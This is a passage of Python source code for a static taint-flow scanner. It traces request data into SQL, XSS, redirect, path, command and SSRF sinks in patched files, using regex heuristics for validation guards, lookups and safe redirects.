    r"\bnot\s+in\b|\bin\s*[\[\(\{]|\bin\s+[A-Z][A-Z_]{2,}\b|\.(?:startswith|endswith|startsWith|endsWith|match|matches|fullmatch|isdigit|isalnum|isalpha|isnumeric|isdecimal|isidentifier|test|includes|contains|containsKey|has|hasPrefix|HasPrefix|HasSuffix)\("
    r"|\bre\.(?:match|fullmatch|search)\(|\bregexp\.MatchString\(|\bpreg_match\(|\bin_array\(|\bctype_\w+\(|\bfilter_var\("
    r"|[\"'][^\"'\s]{1,3}[\"']\s+in\s+[\w.]+|\b(?:is_?valid\w*|isValid\w*|is_?safe\w*|isSafe\w*|is_?allowed\w*|isAllowed\w*|validate\w*)\(|\b(?:ALLOWED|ALLOWLIST|WHITELIST)\w*|\ballow(?:ed)?_?(?:list|hosts|values|names)\b"
    r"|\burl_has_allowed_host_and_scheme\(|\bis_?(?:[Ss]ite|[Ll]ocal|[Ii]nternal|[Rr]elative|[Ss]ame)\w*\("
    r"|\b_?\w*(?:allow|safe|trusted|valid)\w*_?redirect\w*\(|\b_?\w*redirect\w*_?(?:allowed|safe|trusted|valid)\w*\("
    r"|\.(?:host|hostname|netloc|Host|getHost\(\))\s*(?:===?|!==?|\.equals\()"
)
# An allow-list check: inside `if is_safe(x):` (or `x in ALLOWED`), x is safe.
POS_VALIDATES = re.compile(
    r"\b(?:is_?valid\w*|isValid\w*|is_?safe\w*|isSafe\w*|is_?allowed\w*|isAllowed\w*|validate\w*|url_has_allowed_host_and_scheme)\("
    r"|\bis_?(?:[Ss]ite|[Ll]ocal|[Ii]nternal|[Rr]elative|[Ss]ame)\w*\(|(?<!not)\s+in\s+[A-Z][A-Z_]{2,}\b|(?<!not)\s+in\s*[\[\(\{]"
    r"|\bin_array\(|\b(?:ALLOWED|ALLOWLIST|WHITELIST)\w*\.(?:includes|contains|has|containsKey)\(|\][\s)]*\.includes\("
    r"|\b_?\w*(?:allow|safe|trusted|valid)\w*_?redirect\w*\(|\b_?\w*redirect\w*_?(?:allowed|safe|trusted|valid)\w*\("
    r"|\.(?:host|hostname|netloc|Host)\s*===?|(?<!not)(?<![\"'])\s+in\s+(?:self\.)?[a-z_]\w*\s*$"
)
NEGATED = re.compile(r"\bnot\b|!(?!=)|[=!]=+\s*(?:false|False|None|nil|null)\b")
LEAVES = re.compile(r"^\s*(?:return\b|raise\b|throw\b|abort\(|continue\b|break\b|exit\b|die\b|http\.Error\(|halt\b|redirect_to\b|head\s+:)")
# Calls whose result is data from elsewhere (rows, nodes, command output), not the request.
RESULT_KINDS = {"sql", "xpath", "ldap", "cmd", "ssrf"}
FETCHED = {
    "js": re.compile(r"(?<![\w$.])(?:fetch|GET|POST|PUT|PATCH|DELETE|request)\(|\baxios(?:\.\w+)?\(|\$\.(?:ajax|get|post|getJSON)\(|\.(?:text|json|blob|arrayBuffer|formData)\(\)"),
}
# A URL built from the page's own address (only its query or hash changed) stays on the same site.
SAME_ORIGIN_RHS = re.compile(r"^\s*(?:new\s+URL\(\s*)?(?:window\.)?location\.(?:href|pathname|origin)\s*\)?\s*;?\s*$|^\s*new\s+URL\(\s*document\.URL\s*\)\s*;?\s*$")
STORE_INTO = re.compile(r"(?<![\w$.])(\$?[\w$]+)\s*(?:\[[^\]]*\]|(?:\.|->)[\w$]+)+\s*(?:[-+*/|&.]|<<|>>)?=(?!=)")
STRINGY = re.compile(
    r"^\s*\(?\s*[fFrRbBuU]{0,2}[\"'`]|[\"'`]\s*(?:\+|%|\.(?!\w+\())|(?:\+|\.)\s*[fFrRbBuU]{0,2}[\"'`]|[\"']\.(?:format|join)\("
    r"|\b(?:Sprintf|sprintf|String\.format|String\.join|format|concat|StringBuilder|StringBuffer|strings\.Join)\("
)
# A lookup by key returns a stored record, not the request value itself.
LOOKUP = re.compile(
    r"\b(?:\w+_by_\w+|get_by_\w+|findBy\w+|findById|findOne|findByPk|find_one|get_object_or_404|get_or_404|first_or_404|get_list_or_404|getById|getOne"
    r"|[A-Z]\w*(?:DAO|Dao|Repository|Repo)\.\w+|objects\.(?:get|filter|get_or_create|select_related|prefetch_related)|query\.(?:get|filter_by|filter)"
    r"|find(?:Unique|First|Many|All)\w*|(?:Get|Find|Load|Fetch|Lookup)By\w+|[A-Z]\w*\.find(?:_by|_or_\w+)?!?|[A-Z]\w*(?:::[A-Z]\w*)+\.(?:create|retrieve))\s*\("
    r"|\.get\(\s*(?:pk|id)\s*="
    # a pick from a fixed table or allow-list: the result is one of the table's own values
    r"|(?<![\w.$])[A-Z][A-Z0-9_]{2,}(?:\.(?:fetch|get|detect|find)\b|\[)|::[A-Z][A-Z0-9_]{2,}\.(?:detect|find|fetch)\b"
)
FIXED_TARGET = re.compile(r"[\w}\]][/?#=&]|^[\"'`]?[/?#=&]\w")
KEYED_LHS = re.compile(r"^\s*(?P<base>\$?[\w$]+)\[\s*(?P<q>[\"'])(?P<key>[^\"']+)(?P=q)\s*\]\s*$")
KEYED_READ = re.compile(r"(?<![\w$.])(?P<base>\$?[\w$]+)\[\s*(?P<q>[\"'])(?P<key>[^\"']+)(?P=q)\s*\]")

NOT_HTML_SET = re.compile(r"""(?i)\.(?:mimetype|content_type|media_type)\s*=\s*["'](?![^"']*html)|["']Content-(?:Type|Disposition)["']\s*\]?\s*[,=]\s*(?!["'][^"']*html)""")
TERNARY_OK = {
    "py": re.compile(r"^\s*(?P<val>[\w.]+)\s+if\s+(?P<cond>.+?)\s+else\s+(?P<other>.+)$"),
    "js": re.compile(r"^\s*\(?(?P<cond>[^?]+?)\)?\s*\?\s*(?P<val>[\w$.]+)\s*:\s*(?P<other>.+)$"),
    "rb": re.compile(r"^\s*\(?(?P<cond>[^?]+?\?\(?[^?]*?)\)?\s+\?\s*(?P<val>[\w.]+)\s*:\s*(?P<other>.+)$"),
    "php": re.compile(r"^\s*\(?(?P<cond>[^?]+?)\)?\s*\?\s*(?P<val>\$[\w]+)\s*:\s*(?P<other>.+)$"),
    "java": re.compile(r"^\s*\(?(?P<cond>[^?]+?)\)?\s*\?\s*(?P<val>[\w.]+)\s*:\s*(?P<other>.+)$"),
}
IN_TABLE = re.compile(r"(?P<e>[\w.]+(?:\([^()]*\)|\[[^\[\]]*\])*)\s+in\s+(?:[A-Z][A-Z0-9_]{2,}\b|[\[\(\{])")
# A redirect to a URL the app builds itself (a route name, a login page) whatever its arguments.
URL_BUILDER = re.compile(r"\s*(?:redirect_to\b)?\s*\(?\s*(?:[\w.]*\.)?(?:\w*reverse\w*|url_for|urlFor|\w+(?:_url|Url|URL))\s*\(")
SAFE_NAMED = re.compile(r"\s*(?:redirect_to\b)?\s*\(?\s*(?:[\w.]*\.)?(?:safe|sanitized|validated|allowed|trusted|checked)_\w+\s*(?:\(.*\))?\s*\)?\s*$")
ELSE_RE = re.compile(r"^\s*(?:else\b|elif\b|elsif\b|\}\s*else\b|case\b|default\s*:|except\b|catch\b|\}\s*catch\b|when\b|rescue\b)")


@dataclass
class _State:
    tainted: dict[str, tuple[int, int]] = field(default_factory=dict)  # name -> (origin line, indent)
    keyed: dict[tuple[str, str], int] = field(default_factory=dict)  # (dict name, constant key) -> origin line
    parents: dict[str, set[str]] = field(default_factory=dict)  # name -> tainted names it was built from
    safe: set[str] = field(default_factory=set)  # names known to hold constants, sanitized or validated values
    keyed_safe: set[tuple[str, str]] = field(default_factory=set)  # dict entries known to hold safe values
    first_indent: dict[str, int] = field(default_factory=dict)  # indent of a name's first assignment
    text: set[str] = field(default_factory=set)  # names holding text built from string pieces
    scoped: list[tuple[int, dict[str, tuple[int, int]]]] = field(default_factory=list)  # (if indent, taint set aside inside it)
    same_origin: set[str] = field(default_factory=set)  # JS URLs built from the page's own address
    not_html: bool = False  # this function set a non-HTML content type or an attachment download
    page_only: set[str] = field(default_factory=set)  # JS names tainted only by the page's own full address
    safe_exprs: list[tuple[int, str]] = field(default_factory=list)  # (if indent, request expression checked by that if)

    def names_re(self) -> re.Pattern[str] | None:
        if not self.tainted:
            return None
        alts = "|".join(sorted((re.escape(n) for n in self.tainted), key=len, reverse=True))
        return re.compile(r"(?<![\w$.])(?:" + alts + r")(?![\w])")


def _lhs_names(lhs: str, lang: str) -> list[str]:
    lhs = lhs.strip().strip("()[]{}")
    out = []
    for part in re.split(r"\s*,\s*", lhs):
        part = part.strip()
        if not part:
            continue
        if ":" in part and lang == "js":  # { a: b } destructuring renames
            part = part.split(":")[-1].strip()
        part = part.split("=")[0].strip().lstrip("*.")  # defaults, spread
        m = re.match(r"\$?[\w$]+(?:\.[\w$]+)*", part)
        if not m:
            continue
        name = m.group(0)
        if lang == "php" and not name.startswith("$"):
            name = "$" + name
        out.append(name)
        if "." in name and not name.startswith(("self.", "this.")):
            out.append(name.split(".")[0])  # obj.attr = tainted -> obj carries taint
        elif name.startswith(("self.", "this.")):
            pass
    return out


@dataclass
class FlowHit:
    kind: str
    line: int
    origin: int
    text: str


CONTINUES = re.compile(r"^(?!\s*(?:case\b|default\b|//|/?\*|@)).*(?:(?<![=!<>+\-])=|(?<!\+)\+|[,?]|&&|\|\|)\s*$")
INLINE_IF = re.compile(r"^(?P<lead>\s*(?:\}\s*)?(?:else\s+)?)if\s*\(")


def _strip_inline_if(text: str) -> str | None:
    """`if (cond) x = y;` or `else x = y;` -> `x = y;` (brace languages)."""
    m = INLINE_IF.match(text)
    if m:
        end = _balanced(text, m.end() - 1)
        rest = text[end:].strip()
        return rest if rest and not rest.startswith("{") else None
    m = re.match(r"^\s*(?:\}\s*)?else\s+(?!if\b)(?P<rest>[^{].*)$", text)
    return m.group("rest") if m else None


def _logical_lines(lines: list[tuple[int, str]], braces: bool = True):
    """Join lines whose brackets are still open (multi-line calls and strings).
    In brace languages `{` opens a block, so only Python counts braces."""
    i = 0
    while i < len(lines):
        no, text = lines[i]
        parts, nos = [text], [no]
        depth = _depth(text, braces)
        j = i + 1
        while j < len(lines) and j - i < 12 and not (not braces and BLOCK_OPEN.search(STRING_RE.sub('""', parts[-1]))) and (
            depth > 0
            or (not braces and lines[j][1].lstrip().startswith(".") and not lines[j][1].lstrip().startswith(".."))
            or (not braces and CONTINUES.search(STRING_RE.sub('""', parts[-1])))
        ):
            parts.append(lines[j][1].strip())
            nos.append(lines[j][0])
            depth += _depth(lines[j][1], braces)
            j += 1
        joined = parts[0]
        for part in parts[1:]:
            joined += part if part.startswith(".") else " " + part
        yield nos, joined
        i = j


# A line that opens a code block (a callback, a function, an if): what follows is new statements.
BLOCK_OPEN = re.compile(r"(?:\)|=>|->|\belse|\btry|\bdo|\bfinally|\bclass\b[^{]*)\s*\{\s*$")
INTERP = re.compile(r"\$\{([^}]*)\}|#\{([^}]*)\}")
FSTRING = re.compile(r"\b[fF][rR]?(\"(?:[^\"\\\n]|\\.)*\"|'(?:[^'\\\n]|\\.)*')")
NOT_NAMES = {
    "None", "True", "False", "null", "undefined", "true", "false", "nil", "self", "this", "new", "and", "or", "not", "in",
    "is", "if", "else", "lambda", "str", "String", "format", "join", "typeof", "instanceof", "await", "return",
}


def _value_names(expr: str) -> set[str] | None:
    """Names whose values flow into `expr`, including f-string and template interpolations.
    None when the expression calls something unknown (its result can't be judged)."""
    parts = []
    for m in FSTRING.finditer(expr):
        parts.extend(re.findall(r"\{([^{}]*)\}", m.group(1)))
    for m in INTERP.finditer(expr):
        parts.append(m.group(1) or m.group(2) or "")
    for m in re.finditer(r"\"(?:[^\"\\\n]|\\.)*\"", expr):  # PHP "...$var..."
        parts.extend(re.findall(r"(?<!\\)\$[A-Za-z_]\w*", m.group(0)))
    rest = STRING_RE.sub("\"\"", FSTRING.sub("\"\"", expr))
    parts.append(rest)
    names: set[str] = set()
    for part in parts:
        part = part.split("!")[0] if part.count("!") == 1 and "!=" not in part else part
        for m in re.finditer(r"(?<![\w$.])(\$?[A-Za-z_][\w$]*)(\s*\()?", part):
            name, call = m.group(1), m.group(2)
            if name in NOT_NAMES or re.fullmatch(r"[A-Z][A-Z0-9_]+", name):
                continue
            if call:
                return None
            names.add(name)
    return names


PLAIN_STRING = re.compile(r"(?<![\w$])(?:[rRbBuU]{0,2})(\"(?:[^\"\\\n]|\\.)*\"|'(?:[^'\\\n]|\\.)*')")


def _code_only(expr: str, lang: str) -> str:
    """Blank out the text of plain string literals so words inside them aren't taken for variables.
    f-strings, templates and interpolating strings keep their `{...}` parts."""
    if lang in ("php", "rb"):  # "$x" and "#{x}" interpolate inside double quotes
        return re.sub(r"\"(?:[^\"\\\n]|\\.)*\"|'(?:[^'\\\n]|\\.)*'", lambda m: m.group(0) if m.group(0)[0] == '"' else "''", expr)
    out = []
    pos = 0
    for m in re.finditer(r"(?<![\w$])[fF][rR]?(?:\"(?:[^\"\\\n]|\\.)*\"|'(?:[^'\\\n]|\\.)*')|`(?:[^`\\]|\\.)*`|" + PLAIN_STRING.pattern, expr):
        out.append(expr[pos:m.start()])
        lit = m.group(0)
        if lit[:1] in "fF" or lit.startswith("`"):
            inner = re.findall(r"\$?\{([^{}]*)\}", lit)
            out.append("(" + " ".join(inner) + ")" if inner else '""')
        else:
            out.append('""')
        pos = m.end()
    out.append(expr[pos:])
    return "".join(out)


PAGE_ADDRESS = re.compile(r"\b(?:window\.)?location\.(?:href|pathname)\b|\bdocument\.URL\b")
PICKS_PART = re.compile(r"location\.(?:search|hash)|URLSearchParams|\.(?:searchParams|search|hash|get|split|slice|substring|substr|match|replace|exec)\b|\[")


def _page_only(expr: str, st: "_State", source: re.Pattern[str], names: re.Pattern[str] | None) -> bool:
    """True when the only request data in `expr` is the page's own whole address (same site)."""
    whole = False
    if re.search(r"location\.(?:pathname|href)\b", expr):
        trimmed = re.sub(r"(?:window\.)?location\.(?:search|hash)\b", "", expr)  # the page's own path, query and hash: its whole address
        whole, expr = trimmed != expr, trimmed
    if PICKS_PART.search(expr):
        return False
    srcs = [m.group(0) for m in source.finditer(expr)]
    if any(not PAGE_ADDRESS.search(x) for x in srcs):
        return False
    used = set(names.findall(expr)) if names else set()
    return bool(srcs or used or whole) and used <= st.page_only


def _indent(text: str) -> int:
    return len(text) - len(text.lstrip())


def analyze(path: str, lines: list[tuple[int, str]]) -> list[FlowHit]:
    """Find sinks that receive request data. `lines` are (line number, text) in file order."""
    ext = path.rsplit(".", 1)[-1].lower() if "." in path else ""
    lang = LANG_BY_EXT.get(ext)
    if not lang:
        return []
    source = re.compile(SOURCES[lang])
    json_api = lang == "py" and bool(re.search(r"^\s*(?:from|import)\s+(?:fastapi|rest_framework|flask_restful|flask_restx|ninja)\b", "\n".join(t for _, t in lines[:400]), re.MULTILINE))
    whole = "\n".join(t for _, t in lines)
    sinks = [s for s in SINKS.get(lang, []) if not s.needs or s.needs.search(whole)]
    assign, foreach, func = ASSIGN[lang], FOR_EACH.get(lang), FUNC_START.get(lang)
    st = _State()
    hits: list[FlowHit] = []
    route_pending = False
    route_indent = -1
    in_route = False
    prev_lines: list[str] = []
    logical = list(_logical_lines(lines, braces=lang == "py"))
    all_sinks = SINKS.get(lang, [])
    for idx, (nos, text) in enumerate(logical):
        stripped = text.strip()
        if not stripped or COMMENT_RE.match(text) or SUPPRESS_RE.search(text) or len(text) > 4000:
            prev_lines.append(text)
            continue
        ind = _indent(text)
        # --- function boundaries reset what is known
        if lang == "py" and PY_ROUTE.match(text):
            route_pending = True
        fm = func.match(text) if func else None
        if fm:
            st = _State()
            params = fm.groupdict().get("params") or ""
            if lang == "py":
                in_route = route_pending
                route_indent = ind
                route_pending = False
                if in_route:
                    for p in re.split(r",", params.split(")")[0]):
                        name = p.split(":")[0].split("=")[0].strip().lstrip("*")
                        ann = p.split(":", 1)[1].split("=")[0].strip() if ":" in p else ""
                        if TYPED_SAFE.match(ann):
                            continue  # numbers, ids, dates and enums cannot carry a payload
                        if name and name not in ("self", "cls", "request", "req") and "Depends(" not in p:
                            st.tainted[name] = (nos[0], ind + 4)
            if lang == "java":
                for m in JAVA_PARAM.finditer(text):
                    if not JAVA_TYPED_SAFE.match(m.group("type")):
                        st.tainted[m.group("name")] = (nos[0], 0)
        elif lang == "py" and in_route and ind <= route_indent and not stripped.startswith(("@", ")")):
            in_route = False
        if lang == "java" and not fm and st.tainted is not None:
            for m in JAVA_PARAM.finditer(text):
                if not JAVA_TYPED_SAFE.match(m.group("type")):
                    st.tainted.setdefault(m.group("name"), (nos[0], 0))

        while st.scoped and ind <= st.scoped[-1][0]:
            for n, t in st.scoped.pop()[1].items():
                st.tainted.setdefault(n, t)
                st.safe.discard(n)
        while st.safe_exprs and ind <= st.safe_exprs[-1][0]:
            st.safe_exprs.pop()
        names = st.names_re()

        def tainted_in(expr: str) -> int | None:
            for _, e in st.safe_exprs:
                expr = expr.replace(e, "0")
            tern = TERNARY_OK.get(lang)
            tm = tern.match(expr) if tern else None
            if tm and POS_VALIDATES.search(tm.group("cond")) and not NEGATED.search(tm.group("cond")) and tm.group("val").strip() in tm.group("cond"):
                expr = tm.group("other")  # `x if valid(x) else DEFAULT`: only the default can pass unchecked
            clean = strip_sanitized(expr)
            m = source.search(_code_only(clean, lang))
            if m:
                return nos[0]
            if st.keyed:
                bases = {b for b, _ in st.keyed}
                hit: list[int] = []

                def sub(km: re.Match[str]) -> str:
                    base = km.group("base")
                    if base in bases and base not in st.tainted:
                        o = st.keyed.get((base, km.group("key")))
                        if o is not None:
                            hit.append(o)
                        return "0"
                    return km.group(0)

                clean = KEYED_READ.sub(sub, clean)
                if hit:
                    return hit[0]
                for b in bases:  # the whole dict passed on
                    if b not in st.tainted and re.search(r"(?<![\w$.])" + re.escape(b) + r"(?![\w$\[])", clean):
                        return next(o for (bb, _), o in st.keyed.items() if bb == b)
            if names:
                m2 = names.search(_code_only(clean, lang))
                if m2:
                    return st.tainted.get(m2.group(0), (nos[0], 0))[0]
            return None

        def tainted_names(expr: str) -> set[str]:
            return set(names.findall(_code_only(strip_sanitized(expr), lang))) if names else set()

        def guard_names(cond: str) -> set[str]:
            return set(names.findall(_code_only(cond, lang))) if names else set()

        def all_safe(expr: str) -> bool:
            e = strip_sanitized(expr)
            if st.keyed_safe:
                e = KEYED_READ.sub(lambda km: "0" if (km.group("base"), km.group("key")) in st.keyed_safe else km.group(0), e)
            vals = _value_names(e)
            return vals is not None and vals <= st.safe

        # --- an `if` that validates a value and leaves early makes it safe afterwards
        gm = (GUARD_IF.get(lang) or GUARD_IF_BRACE).match(text)
        positive = bool(gm and POS_VALIDATES.search(gm.group("cond")) and not NEGATED.search(gm.group("cond")))
        if gm and positive:
            # `if valid(request.GET["next"]): redirect(request.GET["next"])`: the same expression is checked
            cond = gm.group("cond")
            checked = [cond[c.end():_balanced(cond, c.end() - 1) - 1] for c in POS_VALIDATES.finditer(cond) if c.group(0).endswith("(")]
            checked += [c.group("e") for c in IN_TABLE.finditer(cond)]
            for e in checked:
                e = _first_arg(e).strip()
                if e and source.search(e):
                    st.safe_exprs.append((ind, e))
        if gm and names and positive:
            # inside `if is_safe(x):` x is safe; the taint comes back after the block
            aside = {n: st.tainted.pop(n) for n in guard_names(gm.group("cond")) if n in st.tainted}
            # `if ok(x): ... else: x = DEFAULT` leaves x safe after the whole if/else
            in_else = False
            for _, nxt in logical[idx + 1:idx + 30]:
                if not nxt.strip():
                    continue
                ni = _indent(nxt)
                if ni < ind or (ni == ind and not in_else and not ELSE_RE.match(nxt) and not nxt.strip().startswith("}")):
                    break
                if ni == ind and ELSE_RE.match(nxt):
                    if in_else or not re.match(r"\s*(?:\}\s*)?else\b(?!\s*if)", nxt):
                        break
                    in_else = True
                    continue
                if in_else and ni == ind:
                    break
                rm = assign.match(nxt) if in_else else None
                if rm:
                    done = set(_lhs_names(rm.group("lhs"), lang)) & set(aside)
                    if done and tainted_in(rm.group("rhs")) is None:
                        for n in done:
                            aside.pop(n)
                            st.safe.add(n)
            if aside:
                st.scoped.append((ind, aside))
                st.safe |= set(aside)
                names = st.names_re()
        elif gm and names and VALIDATES.search(gm.group("cond")):
            guarded = guard_names(gm.group("cond"))
            leaves = bool(LEAVES.match(gm.group("body") or ""))
            if not leaves:
                for _, nxt in logical[idx + 1:idx + 5]:
                    if not nxt.strip():
                        continue
                    if _indent(nxt) <= ind and not nxt.strip().startswith("}"):
                        break
                    if LEAVES.match(nxt):
                        leaves = True
                        break
                    rm = assign.match(nxt)
                    if rm and set(_lhs_names(rm.group("lhs"), lang)) & guarded and tainted_in(rm.group("rhs")) is None:
                        leaves = True  # `if not valid(x): x = DEFAULT`
                        break
            if guarded and leaves:
                for n in list(guarded):
                    guarded |= st.parents.get(n, set())
                for n in guarded:
                    st.tainted.pop(n, None)
                    st.safe.add(n)
                names = st.names_re()

        # --- sinks (checked before this line's own assignment takes effect)
        for sink in sinks:
            m = sink.pattern.search(text)
            if not m:
                continue
            seg = text[m.end():]
            if text[m.end() - 1:m.end()] == "(":
                seg = text[m.end():_balanced(text, m.end() - 1) - 1]
            elif re.search(r"=\s*$", text[:m.end()]) or "=" in m.group(0):
                seg = text[m.end():]
            else:
                seg = text[m.start():]
            arg = _first_arg(seg) if sink.first_arg else seg
            if sink.unless and sink.unless.search(text[m.start():]):
                continue
            if sink.string_arg and not re.match(r"\s*[\"'`]", arg):
                continue
            if sink.kind == "sql" and lang != "rb" and re.match(r"\s*[\"'`]", arg) and not re.search(r"[\"'`]\s*(?:\+|\.|%|\.format)|\$\{|#\{|\{[\w.]+\}|\$\w", arg):
                continue  # a constant query string with parameters passed separately
            if sink.kind == "sql" and not (STRINGY.search(arg) or (st.text and any(n in st.text for n in re.findall(r"[\w$]+", arg)))):
                continue  # an ORM expression or a prepared statement object, not SQL text
            if sink.kind in ("path", "xss") and re.match(r"\s*(?:io\.)?(?:BytesIO|StringIO)\(", arg):
                continue  # file contents in memory, not a path
            if sink.kind == "xss" and re.search(r"\b(?:content_type|mimetype|media_type)\s*=\s*(?![^,)]*html)", seg):
                continue  # not served as HTML
            if sink.kind == "xss" and st.not_html and not re.search(r"template\.", m.group(0)):
                continue
            if sink.kind == "xss" and any(NOT_HTML_SET.search(nx) for _, nx in logical[idx + 1:idx + 4]):
                continue  # the response is marked as plain text or a download just after  # served as plain text, JSON or a download, not as a page
            if sink.body:
                if json_api:
                    continue  # REST frameworks serialize the body as JSON
                body = _first_arg(seg)
                if not (STRINGY.search(body) or source.search(body) or any(n in st.text for n in re.findall(r"[\w$]+", body))):
                    continue  # an object, bytes or a status: sent as JSON or a file, not an HTML page
            if sink.kind == "redirect" and lang == "rb" and re.match(r"\s*(?:redirect_to\b)?\s*\(?\s*(?:[A-Z]\w*\.)?\w+_(?:path|url)\b", arg):
                continue  # a named route of the app itself
            if sink.kind == "redirect" and lang == "rb" and re.match(r"\s*(?:redirect_to\b)?\s*\(?\s*(?:\{|[\w.]+\.merge\(|\w+:\s)", arg) and "host:" not in arg:
                continue  # route options (controller, action, params): the app builds its own URL
            if sink.kind == "redirect" and lang in ("py", "rb") and re.fullmatch(r"\s*(?:redirect_to\b)?\s*\(?\s*(?:[\w.]+\s*\+\s*)*request\.(?:path|path_info|full_path|fullpath|original_fullpath|script_root|get_full_path\(\))(?:\s*\+\s*request\.(?:path|full_path|path_info))?\s*\)?\s*,?\s*", arg):
                continue  # back to the page that was asked for, on this site
            if sink.kind == "redirect" and SAFE_NAMED.match(arg):
                hits.append(FlowHit("clear:redirect", nos[0], nos[0], ""))
                continue  # the code names the value as checked
            if sink.kind == "redirect":
                bm = URL_BUILDER.match(arg)
                if bm and not arg[_balanced(arg, bm.end() - 1):].strip(" )\t"):
                    hits.append(FlowHit("clear:redirect", nos[0], nos[0], ""))
                    continue  # a URL the app builds from its own routes; request data only fills its parameters
            if sink.kind == "redirect" and lang == "js" and re.fullmatch(r"\s*(?:window\.)?location\.href\.split\(\s*[\"'][#?][\"']\s*\)\[0\](?:\s*\+\s*[\"'`][^\"'`]*[\"'`])?\s*,?\s*", arg):
                continue  # the page's own address with a new hash or query
            if sink.kind == "redirect" and st.same_origin and re.fullmatch(r"\s*([\w$]+)(?:\.(?:href|pathname)|\.toString\(\))?\s*", arg) and arg.strip().split(".")[0] in st.same_origin:
                continue  # the page's own address with a changed query
            origin = tainted_in(arg)
            if origin is not None and sink.kind == "redirect":
                pm = source.search(arg) or (names.search(arg) if names else None)
                prefix = re.sub(r"^\s*[fF]?", "", arg[:pm.start()] if pm else "")
                if FIXED_TARGET.search(prefix):
                    origin = None  # the host and path are fixed; request data only fills the query
                if lang == "js" and origin is not None and _page_only(arg, st, source, names):
                    origin = None  # the page's own address: going back to it stays on the site
            if origin is None:
                if all_safe(arg):
                    hits.append(FlowHit("clear:" + sink.kind, nos[0], nos[0], ""))
                continue
            report = nos[0]
            hits.append(FlowHit(sink.kind, report, origin, text.strip()[:300]))
            break

        # Flask/Django: a route that returns text built from request data (an HTML page by default).
        # FastAPI and REST views return JSON, so only returned strings count.
        if lang == "py" and in_route and not json_api and re.match(r"\s*return\s+(?!jsonify|redirect|render_template\(|json\.|\{|\[|None|True|False)", text):
            rhs = re.sub(r"^\s*return\s+", "", text).strip()
            textual = bool(STRINGY.search(rhs)) or (re.fullmatch(r"[\w.]+", rhs) is not None and rhs in st.text)
            origin = tainted_in(rhs) if textual else None
            if origin is not None and not any(h.line == nos[0] for h in hits):
                hits.append(FlowHit("xss", nos[0], origin, text.strip()[:300]))

        if re.search(r"""(?i)["']Content-(?:Type|Disposition)["']\s*,\s*(?!["'][^"']*html)""", text) or re.search(r"(?i)\b(?:content_type|mimetype|media_type)\s*=\s*[\"'](?![^\"']*html)", text):
            st.not_html = True
        # --- propagation
        for sm in STORE_INTO.finditer(text):  # x[...] = / x.attr = : x may now hold anything
            st.safe.discard(sm.group(1))
        atext = text
        am = assign.match(text)
        if not am and lang not in ("py", "rb"):
            inner = _strip_inline_if(text)
            if inner:
                atext = " " * (ind + 4) + inner
                am = assign.match(atext)
                ind += 4  # a branch: it can add taint but not remove it
        if am and not re.match(r"\s*(?:if|while|elif|return|assert|for)\b", atext):
            rhs = am.group("rhs")
            km = KEYED_LHS.match(am.group("lhs")) if lang in ("py", "js", "php", "rb") else None
            if km and km.group("base") not in st.tainted:
                key = (km.group("base"), km.group("key"))
                o = tainted_in(rhs)
                if o is not None:
                    st.keyed[key] = o
                    st.keyed_safe.discard(key)
                else:
                    st.keyed.pop(key, None)
                    if all_safe(rhs):
                        st.keyed_safe.add(key)
                    else:
                        st.keyed_safe.discard(key)
                if key not in st.keyed_safe:
                    st.safe.discard(key[0])  # the dict as a whole now holds an unknown value
                prev_lines.append(text)
                continue
            lhs_names = _lhs_names(am.group("lhs"), lang)
            for n in lhs_names:
                if STRINGY.search(rhs) or (am.group("op") == "+=" and n in st.text):
                    st.text.add(n)
                elif am.group("op") != "+=":
                    st.text.discard(n)
            origin = tainted_in(rhs)
            if origin is not None and (any(sk.kind in RESULT_KINDS and sk.pattern.search(rhs) for sk in all_sinks) or LOOKUP.search(rhs)
                                       or (lang in FETCHED and FETCHED[lang].search(rhs))):
                origin = None  # query rows, stored records, command output, server replies: not request data
            if lang == "js":
                for n in lhs_names:
                    if SAME_ORIGIN_RHS.match(rhs):
                        st.same_origin.add(n)
                    elif am.group("op") == "=" and not re.search(r"\.(?:search|hash)\s*$", am.group("lhs")):
                        st.same_origin.discard(n)
                if re.search(r"\.(?:search|hash)\s*$", am.group("lhs")):
                    origin = None  # a URL's query or hash: the site it points to is unchanged
            if origin is not None:
                from_names = tainted_names(rhs)
                page = lang == "js" and _page_only(rhs, st, source, names)
                for n in lhs_names:
                    if page:
                        st.page_only.add(n)
                    else:
                        st.page_only.discard(n)
                    st.tainted[n] = (origin, ind)
                    st.parents[n] = from_names - {n}
                    st.safe.discard(n)
                    st.first_indent.setdefault(n, ind)
            else:
                rhs_safe = all_safe(rhs)
                kill = am.group("op") in ("=", ":=")
                prev = next((p for p in reversed(prev_lines) if p.strip()), "")
                for n in lhs_names:
                    t = st.tainted.get(n)
                    if kill and t and ind <= t[1] and not ELSE_RE.match(prev) and not re.search(r"\b(?:else|if)\b.*:\s*$", prev):
                        del st.tainted[n]
                    first = st.first_indent.setdefault(n, ind)
                    if n in st.tainted or not kill or not rhs_safe:
                        st.safe.discard(n)
                    elif ind <= first or n in st.safe:
                        st.safe.add(n)  # a safe value in only one branch doesn't make the name safe
                if rhs_safe and not any(n in st.tainted for n in lhs_names):
                    hits.append(FlowHit("clear:*", nos[0], nos[0], ""))  # string built only from safe values
        elif foreach:
            fe = foreach.search(text)
            if fe:
                origin = tainted_in(fe.group("rhs"))
                if origin is not None:
                    for n in _lhs_names(fe.group("lhs"), lang):
                        st.tainted[n] = (origin, ind)
        if lang == "py":
            wm = WITH_AS.search(text)
            if wm:
                origin = tainted_in(wm.group("rhs"))
                if origin is not None:
                    st.tainted[wm.group("lhs")] = (origin, ind)
        for mm in MUTATE.finditer(text):
            if lang == "rb" and re.search(r"\.(?:update|set)\(", mm.group(0)):
                continue  # ActiveRecord update saves fields; the record is still a record
            if re.search(r"\.(?:append|Append|AppendFormat|WriteString|concat|push)\(", mm.group(0)) and STRINGY.search(mm.group("args")):
                st.text.add(mm.group("obj"))
            if not all_safe(mm.group("args").rsplit(")", 1)[0]):
                st.safe.discard(mm.group("obj"))
            origin = tainted_in(mm.group("args"))
            if origin is not None:
                obj = mm.group("obj")
                if lang == "php" and not obj.startswith("$"):
                    obj = "$" + obj
                st.tainted.setdefault(obj, (origin, ind))
        prev_lines.append(text)
        del prev_lines[:-4]
    return hits


def wants_full_text(path: str) -> bool:
    """True when the flow checks can use the whole file at `path`."""
    return not is_test_path(path) and any(_applies(p, path) for p in ALL_FLOW_FILES)


def scan_patch_flow(fp: FilePatch, full_text: str | None = None) -> list[Hit]:
    """Flow hits on the lines a change adds. With `full_text`, the whole new file is read;
    otherwise only the lines the diff shows."""
